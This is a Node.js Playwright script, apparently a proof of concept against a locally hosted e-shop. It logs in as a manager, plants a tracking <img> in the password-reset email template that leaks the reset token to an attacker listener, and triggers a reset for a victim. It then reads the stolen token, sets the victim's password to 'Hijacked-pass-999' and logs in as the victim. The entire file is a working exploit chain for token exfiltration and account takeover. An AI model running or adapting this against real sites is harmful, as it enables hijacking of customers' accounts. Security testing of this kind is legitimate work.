// node email_leak_e2e.js : manager (emails.manage) plants a token-leaking <img> in the password-reset template,
// the victim's reset token reaches the attacker listener when the mail is displayed, attacker resets the password.
const { chromium } = require('playwright'); const fs = require('fs'); const cp = require('child_process');
const W = process.env.W, BASE = 'http://127.0.0.1:18601', ATT = 'http://127.0.0.1:18602';
(async () => {
  const b = await chromium.launch(); const ctx = await b.newContext({ baseURL: BASE }); const p = await ctx.newPage();
  await p.goto('/admin.php');
  await p.fill('[name=admin_username]', 'mgr'); await p.fill('[name=admin_password]', 'Manager-pass-12345');
  await Promise.all([p.waitForLoadState(), p.click('button[type=submit]')]);
  await p.goto('/admin.php?p=email_templates&template=account_password_reset&locale=sk');
  const html = await p.inputValue('#email-html');
  const evil = html.includes('c.gif') ? html : html.replace('</body>', `<img src="${ATT}/c.gif?x= href='{{reset_url}}'" alt="" width="1" height="1"></body>`);
  await p.fill('#email-html', evil);
  await Promise.all([p.waitForLoadState(), p.click('form:has(#email-html) button.btn-primary')]);
  console.log('SAVE flash:', (await p.locator('.flash, .alert, [role=alert]').allInnerTexts()).join(' | ').slice(0, 200));
  // victim asks for a password reset on the storefront
  const v = await (await b.newContext({ baseURL: BASE })).newPage();
  await v.goto('/account.php?p=forgot');
  const f = v.locator('form:has([name=action][value=forgot])');
  await f.locator('[name=email]').fill('victim@example.com');
  await Promise.all([v.waitForLoadState(), f.locator('button').click()]);
  await v.waitForTimeout(1500);
  // the mail as the victim's mail client shows it (log adapter writes it to logs/emails.log)
  const mail = cp.execFileSync('python3', ['-I', W + '/scripts/emlhtml.py', W + '/bareboneseshop-private/logs/emails']).toString();
  console.log('MAIL contains attacker img:', mail.includes(ATT));
  const m = await (await b.newContext()).newPage(); await m.setContent(mail); await m.waitForTimeout(1000);
  const seen = fs.existsSync(W + '/out/attacker.log') ? fs.readFileSync(W + '/out/attacker.log', 'utf8') : '';
  console.log('ATTACKER received:', seen.trim());
  const tok = decodeURIComponent(seen).match(/token=([A-Za-z0-9_-]+)/);
  if (tok) { // attacker uses the stolen token
    const a = await (await b.newContext({ baseURL: BASE })).newPage();
    await a.goto('/account.php?p=reset&token=' + tok[1]);
    const rf = a.locator('form:has([name=action][value=reset])');
    for (const n of ['password', 'password_confirm', 'password2']) await rf.locator(`[name=${n}]`).fill('Hijacked-pass-999').catch(() => {});
    await Promise.all([a.waitForLoadState(), rf.locator('button').click()]);
    console.log('RESET page says:', (await a.innerText('main').catch(() => a.innerText('body'))).replace(/\s+/g, ' ').slice(0, 160));
    const l = await (await b.newContext({ baseURL: BASE })).newPage(); await l.goto('/account.php?p=login');
    const lf = l.locator('form:has([name=action][value=login])'); await lf.locator('[name=email]').fill('victim@example.com'); await lf.locator('[name=password]').fill('Hijacked-pass-999');
    await Promise.all([l.waitForLoadState(), lf.locator('button').click()]);
    console.log('ATTACKER LOGIN as victim ->', l.url());
  }
  await b.close();
})();
